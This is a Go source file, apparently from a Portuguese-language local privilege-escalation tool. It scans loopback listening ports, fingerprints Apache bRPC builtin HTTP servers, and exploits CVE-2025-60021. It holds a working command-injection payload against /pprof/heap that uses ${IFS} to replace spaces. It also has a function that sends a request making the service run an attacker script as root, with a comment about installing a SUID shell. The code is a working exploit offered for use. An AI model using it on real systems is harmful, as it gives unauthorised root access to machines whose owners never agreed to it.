package main

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strconv"
	"strings"
	"time"
)

func portasLoopback() []int {
	vistos := map[int]bool{}
	var out []int
	f, err := os.Open("/proc/net/tcp")
	if err != nil {
		return out
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Scan()
	for sc.Scan() {
		campos := strings.Fields(sc.Text())
		if len(campos) < 4 {
			continue
		}
		if campos[3] != "0A" {
			continue
		}
		ap := strings.SplitN(campos[1], ":", 2)
		if len(ap) != 2 {
			continue
		}
		if !strings.EqualFold(ap[0], "0100007F") {
			continue
		}
		p, err := strconv.ParseInt(ap[1], 16, 32)
		if err != nil || vistos[int(p)] {
			continue
		}
		vistos[int(p)] = true
		out = append(out, int(p))
	}
	return out
}

func ehBRPC(porta int) bool {
	cli := &http.Client{Timeout: 3 * time.Second}
	r, err := cli.Get("http://127.0.0.1:" + strconv.Itoa(porta) + "/")
	if err != nil {
		return false
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(r.Body, 8192))
	s := strings.ToLower(string(b))
	return strings.Contains(s, "apache/brpc") ||
		(strings.Contains(s, "/rpcz") && strings.Contains(s, "/hotspots") && strings.Contains(s, "/pprof"))
}

func (c *coletor) checarLoopback() {
	for _, p := range portasLoopback() {
		if !ehBRPC(p) {
			continue
		}
		porta := strconv.Itoa(p)
		cmd := "curl -s -g 'http://127.0.0.1:" + porta +
			"/pprof/heap?display=text&extra_options=inuse_space;id>/tmp/o;chmod${IFS}666${IFS}/tmp/o;'  # <cmd> roda como o dono do bRPC (aqui, root)"
		c.add(Achado{
			FType: "privesc-brpc-pprof",
			Sev:   "crit",
			Title: "Apache bRPC com HTTP builtin em 127.0.0.1:" + porta + " — heap profiler injetável (CVE-2025-60021)",
			Detail: "O /pprof/heap?display=text monta a linha do jeprof concatenando `extra_options` e " +
				"a entrega a um shell (popen); um `;<cmd>;` executa como o dono do processo. " +
				"Se o serviço roda como root (comum em bRPC de exemplo via systemd), é RCE root. " +
				"Precondição: o profiler tem de responder em /pprof/heap (o /hotspots/heap pode estar " +
				"desabilitado e ainda assim /pprof/heap funciona). Use ${IFS} no lugar dos espaços; " +
				"o `-escalar` manda root rodar o payload do escalador e instala a shell SUID.",
			Cmds:  []string{cmd},
			Alvo:  porta,
			Fonte: "/proc/net/tcp + banner HTTP",
		})
	}
}

func (e *Escalador) viaBRPC(porta string) bool {
	req, err := http.NewRequest("GET", "http://127.0.0.1:"+porta+"/pprof/heap", nil)
	if err != nil {
		return false
	}
	req.URL.RawQuery = "display=text&extra_options=inuse_space;sh${IFS}" + e.script + ";"
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	cli := &http.Client{
		Timeout: 15 * time.Second,
		Transport: &http.Transport{
			Proxy:       nil,
			DialContext: (&net.Dialer{Timeout: 4 * time.Second}).DialContext,
		},
	}
	r, err := cli.Do(req.WithContext(ctx))
	if err != nil {
		return false
	}
	io.Copy(io.Discard, io.LimitReader(r.Body, 4096))
	r.Body.Close()
	time.Sleep(500 * time.Millisecond)
	return true
}

func descreverBRPC(porta, script string) string {
	return fmt.Sprintf("bRPC CVE-2025-60021 em 127.0.0.1:%s: injeta `sh %s` como root via /pprof/heap", porta, script)
}
